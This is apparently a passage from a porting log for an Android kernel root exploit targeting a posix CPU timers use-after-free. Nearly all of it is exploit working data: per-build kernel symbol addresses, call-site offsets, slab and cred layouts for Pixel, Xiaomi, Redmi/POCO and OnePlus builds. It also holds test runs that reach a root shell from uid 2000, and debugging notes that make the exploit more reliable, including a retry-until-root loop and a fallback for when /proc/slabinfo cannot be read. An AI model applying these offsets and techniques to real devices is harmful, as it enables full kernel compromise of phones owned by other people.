  `panic_on_warn` `0xffffffc08262ade0` / `0xffffc00082610de0`;
  `root_user` `0xffffffc082652348` / `0xffffc0008263b348`;
  `init_user_ns` `0xffffffc0826520d0` / `0xffffc0008263b0d0`;
  `init_ucounts` `0xffffffc082653ce0` / `0xffffc0008263cce0`;
  `init_groups` `0xffffffc082653810` / `0xffffc0008263c810`.
  `selinux_state - 8` is `avc_latest_notif_update.notif_lock` on both, and
  BTF puts `enforcing` at bit 0. `blobsim2.py` gives the runtime order
  `capability, landlock, safesetid, selinux, bpf` with `lbs_cred`
  landlock 8 / selinux 24, so `selinux_blob_off = 0x8`. The 16K numeric
  layout happens to equal the blazer 16K one, but every value here was
  independently derived from the `cubs` 16K payload.
- **F6** `validate_conf.py`: `0 error(s)` for both. `--selfcheck`:
  `ok (0 failures)` for both; the worst-case node spills into the designed
  retry path on both (`slab 0x2000` 4K, `slab 0x4000` 16K). A 4K image
  booted with the old `6.12.69` conf refuses before kernel access:
  `[-] conf release mismatch: conf=6.12.69-…-ab16108597-4k
  running=6.12.81-…-ab16467452-4k`.
- **F7-F11** all PASS on the first attempt for both profiles
  (`timerroot-port/work/qemu/logs/mass-6.12.81-p11.json`):
  - 4K: slabinfo cross-check pass (`posix_timers_cache` object `0x100`
    at order 1, `task_struct` `0x1750` rounded to `0x1780` for align 64);
    F8 ids `a=334 f=332 n=1029`; F9 probe `recs=4096 kept=4096`,
    `pair agree=1`; F10 leak `made=512 votes=512`; F11 verify
    `resuid=0/0/2000`, `ROOT_SHELL_OK` (re-run under the uid-2000 rule:
    `/tmp/opencode/x/u2000/p11.json`).
  - 16K: slabinfo pass (order 0); F8 ids `a=334 f=332 n=1027`; F9 probe
    `recs=4096 kept=4096`; F10 leak `made=512 votes=512`; F11 verify
    `resuid=0/0/2000`, `ROOT_SHELL_OK` (re-run at the default 3072 MB:
    `/tmp/opencode/x/u2000/p11-16k-3g.json`, transcript
    `logs/6.12.81-…-gf5369e7496cb-ab16467452-16k.f11-pass.log`).
- **F12-F13** need a device, as always (no SELinux policy / KernelSU in
  the QEMU initramfs). **F15** hardware pending; **F16** rows added to
  `docs/supported-devices.md` as `verified in QEMU`.

## December 2026 Pixel monthly — four new builds, eight profiles (CP4A.261205.008 / CP3A.261005.002.A2)

The December Pixel factory images were fetched to check whether the month's
builds still carry the bug, and every kernel that differed from an already
ported one was turned into profiles. Nine distinct kernel payloads came out of
the 25 device images: five 4K builds and their four 16K siblings. One of the
five is `oriole`/`raven`'s October `6.1.162` kernel, which is already ported,
so the month adds **eight** profiles for **four** new builds:

| build | devices | profiles |
|---|---|---|
| `6.12.81-…-gda51e9e59a3c-ab16583845` | cubs, grizzly, kodiak, yogi | `-4k`, `-16k` |
| `6.12.81-…-ge0dafbce8d5c-ab16588451` | frankel, blazer, mustang, rango | `-4k`, `-16k` (16K: frankel/blazer/mustang, `rango` ships none) |
| `6.1.172-…-g685790ab5382-ab16614533` | 14 × 6.1 GKI Pixels | `-4k`, `-16k` (16K: 7 devices) |
| `6.1.172-…-g7275f8d02a81-ab16585500` | stallion | `-4k`, `-16k` |
| `6.1.162-…-g9dd05ae3a1de-ab16261587` | oriole, raven | none — already ported |

Fetching: only the needed members of each ~15 GB factory zip were pulled with
HTTP range requests (`boot.img`, `kernel_16k`, `vendor_boot.img`,
`init_boot.img`, `dtbo.img`, `android-info.txt`), then the `boot.img` kernel
was LZ4-unwrapped to the raw `Image`. Every device's `Image` was hashed before
any derivation, which is what collapsed 25 device images into five 4K payloads
(nine, counting the 16K siblings) — `oriole`/`raven`'s already-ported October
kernel among them.

The Pixel 11 also has a CA-carrier build (`CP4A.261205.008.A2`); its
`boot.img` kernel is byte-identical to the global `B2` one, so it needs no
profile of its own and was not kept.

- **F1** `begin_new_exec` runs the vulnerable order on all eight new payloads
  (`oriole`/`raven`'s October kernel was checked in its own port).
  Disassembled from each factory `Image`; the `posix_cpu_timers_exit` call
  precedes `exit_itimers` in every one:
  - cubs 4K `0xffffffc080324f58` / 16K `0xffffc00080472238`
  - blazer 4K `0xffffffc08032f9a4` / 16K `0xffffc00080472338`
  - 6.1 shared 4K `0xffffffc0083a76c0` / 16K `0xffffc000083a7470`
  - stallion 4K `0xffffffc0083a76c0` / 16K `0xffffc000083a7470`

  The extracted config from each Image has `CONFIG_POSIX_CPU_TIMERS_TASK_WORK=y`
  and `CONFIG_POSIX_TIMERS=y`, so F11 can land; the 4K and 16K members of one
  build share the config.
- **F2** artifacts, per build (all hashes from the factory zips):
  - cubs 4K `5233770fb27c5096…` (42,441,216 B) / 16K
    `684062cfe6b2c999…` (42,355,200 B)
  - blazer 4K `5c77a4689aabaf62…` (42,506,752 B) / 16K `2f91ae28b4c35d52…`
  - 6.1 shared 4K `3e6c9d95468aa60f…` (35,772,928 B) / 16K
    `8cef2a994dd047e2…` (36,620,800 B)
  - stallion 4K `c13f060ec5375cf8…` / 16K `138c58c4159dca0c…`

  `boot.img`, `Image`, `kernel_16k` and `vendor_boot.img` hashes are in each
  conf header. All four `vendor_boot.img` files carry
  `android_arch_task_struct_size=784`, and no factory cmdline sets
  `slub_min_order`.
- **F3** call sites, confirmed by dataflow and disassembly:
  - cubs 4K `timer_site = 0xffffffc0802c85d8` (`alloc_posix_timer+0x24`,
    `kmem_cache_alloc_noprof`, x0 = `posix_timers_cache`),
    `copy_process_low21 = 0xc9d4c` (inlined `dup_task_struct`, first
    `kmem_cache_alloc_node_noprof` at `+0x148`). The 16K sibling is
    `0xffffc000801f86d4` / `0xdfb48` (`do_timer_create+0xa8`, standalone
    `dup_task_struct`).
  - blazer 4K `0xffffffc0802c939c` / `0xc9f78`; its 16K sibling is
    `0xffffc000801f86d4` / `0xdfb48` — the same numbers as cubs 16K, and in
    fact every conf constant of the two 16K payloads is identical
    (`selinux_state 0xffffc000828d99b8`, `panic_on_warn 0xffffc00082610de0`
    and the rest). They are still separate builds with different banners, so
    they need separate profiles; the 4K pair is the one that really differs
    (`timer_site` and `selinux_state` both move).
  - 6.1 shared and stallion 4K `0xffffffc008192f9c` / `0xaba1c`; 16K
    `0xffffc000081930a8` / `0xab98c`. The two 6.1 builds share those sites
    and every conf constant; their symbol tables differ in only four local
    data symbols (`f_midi_longname`, `max_tt_usecs`, `pty_line_name.ptychar`,
    `task_index_to_char.state_char`), none of which this profile reads.
- **F4** geometry: 6.12 `timer_alloc = 0x100`, `k_itimer.timer_node` at
  `0x78`, `sizeof(task_struct) = 0x1440`, `task_cred_off = 0x900`,
  `cred_req 0xb8` → `cred_alloc 0xc0`; 6.1 `timer_alloc = 0x108`,
  `sizeof(task_struct) = 0x12c0`, `task_cred_off = 0x838`, `cred_req 0xb0` →
  `cred_alloc 0xc0`. `task_alloc_bytes` follows the nearest conf in the family:
  the 6.12 profiles carry `sizeof(task_struct) + 0x310 = 0x1750` (as the
  November 6.12 Pixel profiles do), while the 6.1 profiles carry the
  factory-Image `sizeof(task_struct) = 0x12c0` (as the November 6.1.172
  profile does). `scan_task_allocs()` matches the conf value, `+ 0x310` and
  `0x1640`, so either convention works — the rule is to copy the nearest conf,
  not to invent a value. Every 6.1 profile states the cred offsets
  explicitly, since the field layout differs from 6.6/6.12.
- **F5** symbols re-derived from each December `vmlinux`; `selinux_state - 8`
  is `avc_latest_notif_update.notif_lock` on all of them and BTF puts
  `enforcing` at bit 0. 6.12 LSM order is `landlock, selinux` in the cred
  blob → `selinux_blob_off = 0x8`; 6.1 has selinux only → `0x0`.
- **F6** `validate_conf.py`: **0 errors on all eight**, each cross-checked
  against its own vmlinux + BTF (6/6 symbols, both call sites,
  `alloc_req_off = 0x10`); `--selfcheck` in QEMU: 12 checks, 0 failures on
  every profile. The worst-case node spills into the designed retry path on
  all of them (`slab 0x2000` 4K, `slab 0x4000` 16K). Whole tree at this
  point: `validate_conf.py` 0 errors on all 72 profiles (45 generic + 27
  Samsung/unsupported/`dirty/`).
- **F7-F11** all PASS in QEMU against the factory `Image` at the profile's
  page size, run as uid 2000 (`runhigh: uid=2000 euid=2000 gid=2000` in every
  `f11-pass` transcript):

  | profile | slabinfo | F8 ids | F10 leak | F11 |
  |---|---|---|---|---|
  | cubs 4K | order 1, obj 0x100; task 0x1780 | a=334 f=332 n=1029 | 512/512 | `resuid=0/0/2000` |
  | cubs 16K | order 0 | a=334 f=332 n=1025 | 512/512 | `resuid=0/0/2000` |
  | blazer 4K | order 1, obj 0x100 | a=334 f=332 n=1029 | 512/512 | `resuid=0/0/2000` |
  | blazer 16K | order 0 | a=334 f=332 n=1025 | 512/512 | `resuid=0/0/2000` |
  | 6.1 shared 4K | order 1, obj 0x108; task 0x12c0 | a=263 f=261 n=1029 | 512/512 | `resuid=0/0/2000` |
  | 6.1 shared 16K | order 0 | a=263 f=261 n=1027 | 512/512 | `resuid=0/0/2000` |
  | stallion 4K | order 1, obj 0x108; task 0x12c0 | a=263 f=261 n=1029 | 512/512 | `resuid=0/0/2000` |
  | stallion 16K | order 0 | a=263 f=261 n=1027 | 512/512 | `resuid=0/0/2000` |

  The initial 6.1 runs used a hand-adjusted `task_alloc_bytes = 0x15d0`,
  which is the phone's request rather than the factory-Image size; the
  scanner matched it, but the profiles were rewritten to the factory `0x12c0`
  (matching the November 6.1.172 profile and the scanner's `+ 0x310` arm) and
  all four 6.1 profiles re-run. One earlier shared-6.1-16K attempt landed the
  write and reaped the zombie, then died in `rb_erase` on the un-reclaimed
  node (`Unable to handle kernel paging request at ffff000000000000`,
  `pc: rb_erase+0x8c`, `lr: timerqueue_del+0x48`) — the known
  `timerqueue_del` → `rb_next` race, not a profile error. Every profile in the
  final recorded run passed F11 on the first attempt.
- **F12-F13** need a device (no SELinux policy / KernelSU in the QEMU
  initramfs). **F15** hardware pending; **F16** rows added to
  `docs/supported-devices.md` as `verified in QEMU`.

Two things to carry into future monthly ports:

- A rebuild can keep every constant and change only the banner. Both December
  6.12.81 builds landed on the *same* `timer_site`, `copy_process_low21` and
  `selinux_state` values as their November counterparts, but the banner moved,
  so `uname -r` no longer matches the November profile and a new conf is
  mandatory. Deriving is fast after the first one for a family: run
  `scripts/derive_conf.py` on the new `Image` and diff against the nearest
  conf; a one-line diff means the port is a re-banner.
- The monthly can also split a family. December is the first Pixel release
  where the 6.1 GKI family is not one binary: `stallion` (Pixel 10a, `.B4`)
  moved to its own build while the other fourteen stayed on the shared one.
  Hash the `Image` of every device rather than trusting the family row in the
  previous month's table.

## Xiaomi 15 (dada / 24129PN74C), HyperOS 4.0 global — `OS4.0.0.11.XOCMIXM`, 6.6.118-android15-8-g0908354dac1b-ab16143355-4k

Ported from the shipped incremental OTA
`dada_global-ota_full-OS4.0.0.11.XOCMIXM-user-17.0-19e034272e.zip`
(metadata: `post-build=OS4.0.0.11.XOCMIXM`, `pre-device=dada`,
Android 17 / `CP2A.260605.016`, security patch 2026-09-01, payload
`8766355211` bytes, SHA-256 from `payload_properties.txt`). Artifacts
extracted locally into `timerroot-port/work/xi/` (boot, vendor_boot,
dtbo, unpacked kernel/ramdisk/bootconfig, reconstructed vmlinux+BTF):
boot image SHA-256 `3e8f0134cb685336a4a9b84916036beb48cbee9b2310776c0406278bce83c9e8`,
kernel raw SHA-256 `1073400e04a4cf94871b40a230b42af0078ff3f07aa6a52bff0469f0c127195b`.
Different kernel binary from the existing OS3.0.307.0.WOCCNXM port
(`6.6.118-...-abogki519650608-4k`), so a separate conf is required.

- **F1** same vulnerable ordering as other 6.6 builds:
  `exec_mmap -> exec_task_namespaces -> posix_cpu_timers_exit -> exit_itimers`;
  `CONFIG_POSIX_CPU_TIMERS_TASK_WORK=y`; `CLOCK_PROCESS_CPUTIME_ID`
  returns `2,3,0`. Confirmed empirically by the F11 zero-write endgame
  reaching uid 0 against the real factory kernel in QEMU.
- **F2** `init_posix_timers` creates `posix_timers_cache` with size `0x108`,
  flags `0x4040000` (SLAB_PANIC|SLAB_ACCOUNT). `do_timer_create` allocates
  from it (`0xffffffc08234c760`) at `0xffffffc080195d4c` ->
  `timer_site 0xffffffc080195d50`. `copy_process` allocates `task_struct`
  from `task_struct_cachep` (`0xffffffc082325990`) via
  `kmem_cache_alloc_node` at `0xffffffc0800ab938` ->
  `copy_process_low21 0xab93c`.
- **F3** BTF layout: `cred` `0xb8` (`uid 0x8`, `euid 0x18`,
  `cap_inheritable 0x30`, `security 0x80`, `user 0x88`, `user_ns 0x90`,
  `ucounts 0x98`, `group_info 0xa0`); `task_struct` `0x12c0`
  (`cred 0x820`, `real_cred 0x818`); `k_itimer` `0x108` (`it 0x78`,
  `rcu 0xf8`).
- **F4** `cred_req 0xb8`, `cred_alloc 0xc0` (SLAB_HWCACHE_ALIGN rounds
  the `0xb8` cred object up to `0xc0`), `cred_cap_off 0x30`,
  `cred_cap_count 5`, `fake_cred_off 0x18`. `task_struct` base `0x12c0`
  plus `0x200` (cmdline `android_arch_task_struct_size=512`, capped at
  `0x400` by `task_struct_vendor_size_setup`) -> `task_alloc_bytes 0x14c0`.
  BTF cross-check: `task_cred_off 0x820`. `timer_alloc 0x108`,
  `timer_node_off 0x78`, `alloc_req_off 0x10` (bytes_req - call_site in
  `trace_event_raw_kmem_cache_alloc`).
- **F5** `selinux_state 0xffffffc08236a2e0` (`enforcing` @ +0),
  `panic_on_warn 0xffffffc08211ae0c`, `root_user 0xffffffc08213f1e0`,
  `init_user_ns 0xffffffc08213ef50`, `init_ucounts 0xffffffc082140cb0`,
  `init_groups 0xffffffc082140740`, `task_struct_cachep 0xffffffc082325990`,
  `posix_timers_cache 0xffffffc08234c760`. All 6 conf symbols match the
  reconstructed vmlinux exactly.
- **F6** `selinux_blob_sizes{cred=24,...}` is the only cred-blob contributor
  in ordered LSM init for this build (`capability, selinux, bpf, integrity`;
  bpf lbs_cred 0, landlock absent) -> `selinux_blob_off 0x0`. Conf
  `conf/cve-2026-98260/6.6.118-android15-8-g0908354dac1b-ab16143355-4k.conf` passes
  `validate_conf.py` (slab `0x2000` obj `0x108`: worst node `0x1f68`
  cred_end `0x2038` spills/retry path, same class as OS3; `alloc_req_off
  0x10` matches BTF).
- **F7–F11 / F14 (QEMU)** booted the real arm64 `Image` from this boot.img
  in `qemu-system-aarch64` at 4K pages with
  `android_arch_task_struct_size=512` and `slub_min_order=1`, using the
  shipped aarch64 `timer` binary through `mass.py`. All gates PASS:
  `slabinfo` (`posix_timers_cache` obj `0x108`/order 1, `task_struct` obj
  `0x14c0` confirming the vendor extension),
  `F7_target` (release/site `0xffffffc080195d50`),
  `F8_ids` (`a=275 f=273 n=1029`), `F9_probe` (`recs=4096 kept=4096`,
  base/page-pair agree), `F10_leak` (`made=512 votes=512`). The original
  F11 transcript reported `uid=0 euid=0 resuid=0/0/0`, but that run was
  still PID 1/root: the child is root before the plant, so the check
  proved nothing about the cred write. After the harness started dropping
  to uid 2000, 1/4 eight-CPU replays reproduced the device failure
  exactly — `free_seen=1 burst hit=1`, `plant1 reaped status=0x9`,
  `cred writes landed`, then `[child] woke uid=2000 euid=2000` and
  `cred writes did not land`. The reclaim/reap success flags do not prove
  the stale `rb_erase` ran on the payload; when the free lands after the
  phase-1 burst the page can be recycled after the erase has already
  passed. `p7a/timer_p7a.c` now reads the child's real uid from
  `/proc/<pid>/status` after each plant and retries the whole plant (fresh
  pool, fresh target) up to six times until it is actually 0. With that
  fix the uid-2000 harness passes: 8/8 eight-CPU runs reached
  `ROOT_SHELL_OK` (one needed a second plant), and `mass.py` reports
  `F11_verify=PASS(resuid=0/0/2000)` because an unprivileged `setuid(0)`
  from a zeroed real uid cannot clear the saved uid. Transcripts:
  `timerroot-port/work/qemu/logs/mass-dada-os4.json` (old root run),
  `mass-dada-fixed2.json` (uid-2000 run). Rebuilt binary
  `p7a/timer_p7a` sha256 `6cf47fb8…`.

Runtime gates still pending for this build: **F12–F13** KernelSU manager
smoke, **F15** hardware verification (needs a physical dada device). Port
status: static re-derivation (F1–F6) and QEMU runtime (F7–F11, F14) complete;
hardware/manager gates remain.

**First hardware attempt (2026-11-21, uid 2000):** failed with the pre-fix
binary staged (`sha256 1da4329d…`, 2,144,472 bytes). `timer-shell-dada-OS4-1.log`
shows `plant attempt 1/3`, `free_seen=1 burst hit=1`, `plant1 reaped status=0x9`,
`cred writes landed`, then `[child] woke uid=2000` / `cred writes did not
land` — the exact signature reproduced in QEMU before commit `97f1d71`.
`timer_last-dada-OS4-1.log` stops after the profile line (dirty device; reboot
required between attempts). The beta workflow now force-refreshes the rolling
beta asset (`plant attempt %d/6`) on every app run and every auto-root boot,
because the shell service keeps a stale protocol-3 binary across APK updates.
F15 re-run with the refreshed binary is still pending.

**Second hardware attempt (2026-11-23, kernel root then KernelSU load fails):**
the zero-write endgame succeeded (`[child] woke uid=0`, `resuid=0/0/2000`,
`root shell ready`), then every `fake` stage failed with
`[+] plant1 free_seen=1 burst hit=1` / `plant1 reaped status=0x9` followed by
`[child] woke uid=2000 euid=2000 mode=fake` and
`[fake] worker setuid(0)=-1 errno=1`. The app reported
`the exploit parked before loading ksud`, which blames ksud for a failure that
happened before it ran.

Root cause is **slab geometry, not the fake-cred trail**. `[base]` in the same
log tells it:

```
13:42:18  [base] ... count=483 order=1 size=0x2000   <- zero stage, works
13:42:20  [base] ... count=31  order=0 size=0x1000   <- every fake stage
```

`posix_timers_cache` on this device is `248 248 264 31 2` in `/proc/slabinfo`:
object 264, **31 objects, 2 pages** — order 1, 8K, which is what the conf says.
The order-0 vote is an artefact of the vote itself: it pairs a slab with the
`mm_page_alloc` that created it, so it only sees slabs allocated inside the
capture window. Once an earlier run has warmed the cache, `timer_create()`
serves free objects from existing slabs, almost nothing is allocated, and the
vote collapses. Cross-checking every victim pointer in the log against both
geometries:

| run | victim | offset in used slab | `% timer_alloc` | offset in 8K slab |
|---|---|---|---|---|
| 13:42:18 zero | `…27c8ef78` | `0x0f78` | 0 | `0x0f78` |
| 13:42:20 fake | `…6d8ab9c8` | `0x09c8` | **128** | `0x19c8` |
| 13:43:16 fake | `…18a29080` | `0x0080` | **128** | `0x1080` |

So with `slab_size = 0x1000` the payload is built at `V & 0x0fff`, half a slab
away from the object the kernel erases at `0x19c8`, and the 4K skbuffs only
ever cover the half without the node. The stale node is never overwritten, the
erase finds zeroes, and the child keeps uid 2000 while every
`hit=1`/`reaped status=0x9` line still looks healthy.

Fixes:
- `slabinfo_geometry()` reads `posix_timers_cache`'s `pagesperslab` and makes
  it authoritative (`[+] slab geometry confirmed by slabinfo: order=1
  size=0x2000 obj=264 per=31`), overriding a disagreeing conf. The vote is now
  only used for the linear-map base.
- `calibrate_base()` drains the free objects slabinfo reports before
  measuring, so the vote sees a cold cache again.
- `vote_base()` no longer silently drops votes past the 64th distinct key.
- `run_plant()` rejects a victim whose in-slab offset is not a multiple of
  `timer_alloc` and retries, with a base fallback so calibration cannot hard-fail.
- The app now reports `the fake credential did not take effect, so ksud never
  ran` instead of blaming ksud.

QEMU re-run on the identical OS3 6.6.118 dada Image (2026-11-24) passed as
`uid=2000`: `runhigh: uid=2000 euid=2000 gid=2000`, slabinfo geometry
`order=1 size=0x2000 obj=264 per=31`, `[base] count=512 order=1`, and
`child report uid=0 euid=2000 setuid(0)=0 resuid=0/0/2000` + `ROOT_SHELL_OK`.
The fake stage reached `[child] woke uid=0 euid=0 mode=fake` and
`[fake] worker setuid(0)=0`; `KSU_MISSING` is expected because the initramfs has
no manager. The stock initramfs leaves kernel-created slabinfo `0400`, so it
also exercised the address-periodicity fallback. A second, audit-only
initramfs exposed slabinfo to uid 2000 and exercised the authoritative read and
both endgames. Evidence: `logs/mass-dada-os3-uid2000-20261124.json` and
`logs/dada-os3-uid2000-{zero,fake}{,-slabinfo}-20261124.log`.

The beta workflow for fix commit `5adcee3` also completed successfully
(run `45316418891`). Its `timer` asset is 2,164,208 bytes, sha256
`1ece3a4c7d9853128d6727dafbfc2a6170df8dcca0e35f2af938c36d19142dc2`, and its
`.text` is byte-identical to the locally rebuilt binary used for these QEMU
replays. The later source edits only correct comments; the rebuilt tracked
`p7a/timer_p7a` is an NDK r29 build of the current source,
2,153,512 bytes, sha256
`c9706844bfd0a4567123fd3652512a1eabe7b0833c04f689d13280e6697571f0`, with
the same `.text`. Hardware re-test on the affected Android 15 device is still
pending.

**Why `/proc/slabinfo` can be a usable oracle without root:** the Linux
kernels inspected here create it `root:root 0400`; Android userspace may then
apply `chown root log /proc/slabinfo` and `chmod 0440 /proc/slabinfo`. The Xiaomi
`dada` OS4 field probe proves effective access for that exact build: it ran as
`uid=2000` with supplementary `gid=1007(log)` under enforcing SELinux and printed
`posix_timers_cache 248 248 264 31 2`. The probe did not record the inode mode,
label or init rule. A separate live Pixel 7a (`lynx`, Android 17) reference
recorded all four links: `root:log 0440`, label
`u:object_r:proc_slabinfo:s0`, supplementary gid 1007, and a loaded policy
allowing `shell proc_slabinfo:file read`; its matching system `init.rc` contains
the DAC pair. That Pixel evidence is a reference, not proof of the Xiaomi init
configuration. All four links — kernel mode, later userspace DAC change, shell
group, and SELinux label/rule — matter. The contrast in the Xiaomi probe is
`/sys/kernel/tracing/events/timer/...` returning `Permission denied`, which is
exactly why geometry must come from slabinfo rather than tracing metadata.
The exploit already depended on this (`slab_usage()`, `slab_active()`), and the
log's `[slab] pre-exec active=…` lines are those calls succeeding as uid 2000.
If any link is absent, `derive_order_from_ptrs()` recovers the order from
address periodicity alone: on the 11 victim addresses above it scores order 1 at
11/11 aligned (31 objects/slab) against 5/11 for order 0, so the fallback
reaches the same answer with no slabinfo and no root. See
[the factory-image audit](docs/slabinfo-access-audit.md) for which images prove
each link and which remain inconclusive. That audit confirms the exact Pixel 9a
`tegu` CP3A.261005.005 factory set statically, including its product
`system.img`; the remaining offline-only sets are inconclusive, and none is
unsupported.

**Same release string, different text (the `moon` failure class).** A field log
from a device reporting `moon` with
`6.6.118-android15-8-ge56cf6b09cca-ab15511674-4k` — the `kunzite`/`goya`
release, and the only profile that release selects — died at
`[base] made=512 site=0 slide=0 best=0 count=0` with slabinfo confirming
`order=1 size=0x2000 obj=264 per=31`. Geometry, page-event ids
(`page_alloc=275 page_free=273 pairs=1029`) and the PID filter were all fine,
so the trace held no `kmem_cache_alloc` record whose `call_site` matched
`timer_site`. `TIMER_SITE_LOW21` is KASLR-invariant (the arm64 slide is 2 MB
aligned), so that is a text-layout difference, not a slide: a vendor build on
the same GKI tag with a different defconfig moves `do_timer_create`'s call
site. The 6.6.118 family alone already has `0x195d48` (kunzite/goya),
`0x195d50` (dada), `0x195d94` (iolite) and `0x1a4dfc` (Samsung).

Two real defects were found while chasing it, neither sufficient to explain
this log on its own:

- `enable_events()` wrote the three `enable_event:kmem:…` commands to
  `events/kmem/rss_stat/trigger` and ignored every result. A rejected write
  left a run with the page events on — so `ids` passed and looked healthy —
  and `kmem_cache_alloc` off, which is exactly `site=0 count=0`. Verified in
  QEMU with the trigger `chmod 444` as uid 2000: the old binary exits 1 right
  after the banner, the fixed one reads every event back, retries through
  `events/kmem/<event>/enable`, and completes the run.
- `pin()` ignored `sched_setaffinity()` failure. Every capture reads one CPU's
  `trace_pipe_raw`, so a denied pin (vendor cpuset for the shell domain)
  traces a buffer the allocations never touched and again produces
  `site=0 count=0`. The binary now falls back to an allowed CPU and logs
  `[!] cannot pin to cpu …`.

Calibration now names the three empty-scan cases instead of only printing
`site=0 count=0`: no `kmem_cache_alloc` records at all (event off), none with
`bytes_req == bytes_alloc == timer_alloc` (object size differs), or the size
matches but no `call_site` has the profile's low21 — in which case it prints
the captured sites (`observed call_site=… low21=… count=…`) so the device can
be ported. The `bestc < 4` floor stays: the base is the physical-page anchor
used when `pair_slab_pfn()` misses, so a 1-3 vote base is a wrong-address
write, and a slabinfo-confirmed *geometry* does not confirm the *pairing*.
QEMU 6.6.118 gates re-run after the change: `slabinfo`, `F7_target`,
`F8_ids`, `F9_probe`, `F10_leak` and `F11_verify`
(`resuid=0/0/2000`, `ROOT_SHELL_OK`) all pass on the factory Image.

## Redmi Turbo 4 Pro / POCO F7 (`onyx`) — three builds, no new conf

This is a device-identity check, not a new port. All three factory builds ship
a decompressed `Image` that is byte-identical to one already profiled above, so
no constants were derived from an onyx device. The F1–F11 results belong to the
payloads named here; the 304 image was additionally booted in QEMU (see F7–F11
below) rather than cited from the `kunzite` run.

| build | Image SHA-256 | identical payload | conf | vendor task size |
|---|---|---|---|---|
| `OS3.0.303.0.WOLMIXM` | `81181e8321e655acbce601faff94ab1610f9b825869a56a1c0e5bfcf9db1126c` | `kunzite` | `conf/cve-2026-98260/6.6.118-android15-8-ge56cf6b09cca-ab15511674-4k.conf` | absent → `task_alloc_bytes 0x12c0` |
| `OS3.0.304.0.WOLMIXM` | `81181e8321e655acbce601faff94ab1610f9b825869a56a1c0e5bfcf9db1126c` | `kunzite` | `conf/cve-2026-98260/6.6.118-android15-8-ge56cf6b09cca-ab15511674-4k.conf` | absent → `task_alloc_bytes 0x12c0` |
| `OS4.0.4.0.XOLCNXM` | `1073400e04a4cf94871b40a230b42af0078ff3f07aa6a52bff0469f0c127195b` | `dada` OS4 | `conf/cve-2026-98260/6.6.118-android15-8-g0908354dac1b-ab16143355-4k.conf` | `512` → `task_alloc_bytes 0x14c0` |

All are `6.6.118-…-4k`. The vendor-size check is the point of this entry:
the onyx builds share a kernel series but not the
`android_arch_task_struct_size=` parameter (OS3 has none, OS4 sets 512), so a
match by banner alone would pick a conf with the wrong `task_alloc_bytes`.
Neither conf pins `device_model`; both select on release only. The `kunzite`
payload's evidence is in [the 6.6.118 section](#66118--xiaomi-15-redmi-note-15--17)
and the `dada` OS4 payload's in [its section](#xiaomi-15-dada--24129pn74c-hyperos-40-global--os40011xocmixm-66118-android15-8-g0908354dac1b-ab16143355-4k).
F12–F16 remain pending for onyx hardware.

- **F1** `OS3.0.304.0.WOLMIXM` (the full OTA, build ID
  `BP2A.250605.031.A3`): banner
  `6.6.118-android15-8-ge56cf6b09cca-ab15511674-4k`, 4K pages,
  `CONFIG_POSIX_CPU_TIMERS_TASK_WORK=y`. `begin_new_exec()` keeps
  `posix_cpu_timers_exit` at `0xffffffc0803d525c` before `exit_itimers` at
  `0xffffffc0803d526c` — the bug is present.
- **F2** boot.img `03225cf4…e9b2d` → `Image` `81181e83…9db1126c` (36 801 024 B),
  byte-identical to `kunzite`/`mist` and to the 303 build. BTF carved at
  `0x17174d4`, 6 118 029 B (`819543b2…66b379b`, also identical); 110 104
  symbols. `vendor_boot` `b69839d9…03c818` and `dtbo` `93f81d61…3c792a99`
  carry no `android_arch_task_struct_size=` (bootconfig identical to 303).
- **F3/F4/F5** re-derived rather than copied: `timer_site
  0xffffffc080195d48` (from `bl kmem_cache_alloc` at `…5d44`),
  `copy_process_low21 0xab93c` (`bl kmem_cache_alloc_node` at `…b938`),
  `cred` `0xb8`/`0xc0`, `k_itimer` `0x108` with `it` at `0x78`,
  `task_struct` `0x12c0` with `cred` at `0x820`, and the six symbols
  `selinux_state 0xffffffc08236a2e0`, `panic_on_warn 0xffffffc08211ae0c`,
  `root_user 0xffffffc08213f1e0`, `init_user_ns 0xffffffc08213ef50`,
  `init_ucounts 0xffffffc082140cb0`, `init_groups 0xffffffc082140740`.
  `selinux_blob_off 0x0` (LSM registry `capability,selinux,bpf,integrity`;
  landlock contributes no cred blob). `scripts/derive_conf.py` output is
  field-for-field equal to the bundled `kunzite` conf.
- **F6** `validate_conf.py` 0 errors.
- **F7–F11** re-run with the 304 `Image` in QEMU (`mass.py --image`), not
  cited from the kunzite run: `slabinfo` PASS, `F7_target` PASS, `F8_ids`
  PASS (a=275 f=273 n=1029), `F9_probe` PASS (recs=4096 kept=4096),
  `F10_leak` PASS (made=512 votes=512), `F11_verify` PASS
  (`resuid=0/0/2000`, `ROOT_SHELL_OK`).
- The 304 `boot.img` differs from 303 only inside the AVB signature block
  (542 bytes at `0x231e100`); kernel, ramdisk and cmdline are identical.

## OnePlus 13 (CPH2653), OxygenOS/ColorOS 17.0.0.102 (EX01) — `6.6.118-android15-8-gc4127a25dcf3-ab15863337-4k`

Factory artifacts supplied in `timerroot-port/oneplus/Oneplus13/CPH2653_17.0.0.102(EX01)/`
(`boot.img`, `init_boot.img`, `vendor_boot.img`; 4K pages, no
`android_arch_task_struct_size=` on the vendor command line or in
`vendor_boot`'s bootconfig/`dtb`). Work tree:
`timerroot-port/work/oneplus13/` (`boot/kernel`, `vmlinux`, `btf.bin`,
`vb/`); the `mass.py` workspace entry is `work/xi/oneplus13-boot/`.

`mass.py` actually resolves this conf to the **pre-existing** `work/xi/dg4-boot/`
entry (an OTA payload unpacked on 20 Nov, before this port) whose `kernel` is
byte-identical to the supplied `boot.img`'s Image
(`3ccbdb1b…607bad24`, verified with `sha256sum` on both paths). The
`oneplus13-boot/` symlink dir exists so the validator can find
`vmlinux`/`btf.bin`/`pagesize`; the QEMU runs boot `dg4-boot/kernel`. The
two `boot.img`s are not identical as files (1 908 differing bytes, AVB/
signature area) but their kernels are.

- boot.img sha256 `b83602958c464a6a344589cd41b1fceec49f8e1d2513e215afcd003f93493bd4`
- Image sha256 `3ccbdb1b4bd1c8610b4d6fd987ea9247ca95b43c0ddd21d3e51de771607bad24`
  (36 801 024 bytes, `ARM\x64` at +56, BTF blob at file offset `0x1717d64`,
  6 118 877 bytes, sha256 `369f09626d9e546d6d140abc388f1cd6f7a022d8d26798d73e7a291d43bfb2c2`)
- vmlinux (reconstructed, 110 141 symbols) sha256 `2e22f82c71e6d84100e6499b2953ed5f9581c5ac217f41cc11c7e0bb70ca084b`
- vendor_boot.img sha256 `ba81b50a633cfc4b7a720110d32e5db8735d5b48fefbaddda2790aee67d86b8b`;
  `init_boot.img` sha256 `10241baad4a0d535d13ec7e9e81601a32a1e49a4fb9b15b2f3fb80e257361f8f`

